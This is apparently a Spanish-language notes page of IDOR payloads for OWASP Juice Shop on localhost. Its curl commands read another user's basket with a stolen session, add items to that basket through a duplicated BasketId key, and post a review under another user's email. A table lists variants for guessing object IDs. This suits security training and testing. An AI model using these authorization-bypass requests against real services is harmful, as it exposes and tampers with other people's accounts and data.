# Payloads — idor

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/04-idor-basket.md`.
> El resto de payloads de esta página no se ha ejecutado.

```bash
BASE=http://localhost:3000
login(){ curl -s "$BASE/rest/user/login" -H 'Content-Type: application/json' \
  -d "$(jq -n --arg e "$1" --arg p "$2" '{email:$e,password:$p}')"; }
# A y B salen de creds.md
A=$(login "$EMAIL_A" "$PASS_A"); TA=$(jq -r .authentication.token <<<"$A"); BA=$(jq -r .authentication.bid <<<"$A")
B=$(login "$EMAIL_B" "$PASS_B"); BB=$(jq -r .authentication.bid <<<"$B")
```

## Lectura: cesta de B con la sesión de A
```bash
curl -s "$BASE/rest/basket/$BA" -H "Authorization: Bearer $TA" | jq .data.UserId   # control
curl -s "$BASE/rest/basket/$BB" -H "Authorization: Bearer $TA" | jq .data.UserId   # bug si es el id de B
```

## Escritura en la cesta de B: clave JSON duplicada
El servidor valida el **primer** `BasketId` y guarda el **último**.
```bash
curl -s "$BASE/api/BasketItems" -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
  -d "{\"ProductId\":1,\"BasketId\":\"$BA\",\"quantity\":1,\"BasketId\":\"$BB\"}"
```

## Suplantación de autor
```bash
curl -s -X PUT "$BASE/rest/products/1/reviews" -H 'Content-Type: application/json' \
  -d "$(jq -n --arg a "$EMAIL_B" '{message:"prueba-idor",author:$a}')"
```
Feedback: `POST /api/Feedbacks` con `UserId` de B (captcha en `GET /rest/captcha`).

## Variantes
| Técnica | Ejemplo |
|---|---|
| Vecinos | `id-1`, `id+1` |
| Tipo distinto | `"5"`, `5`, `[5]` |
| Clave duplicada | `{"id":1,"id":2}` |
| Otro verbo | leer da 403 → probar `PUT` |

## Controles que sí funcionan
`GET /api/Addresss/:id` y `GET /api/Cards/:id` filtran por `UserId` en v20.5.0: no
los reportes sin prueba. `PUT /api/Addresss/:id` no muestra ese filtro (ver leads).
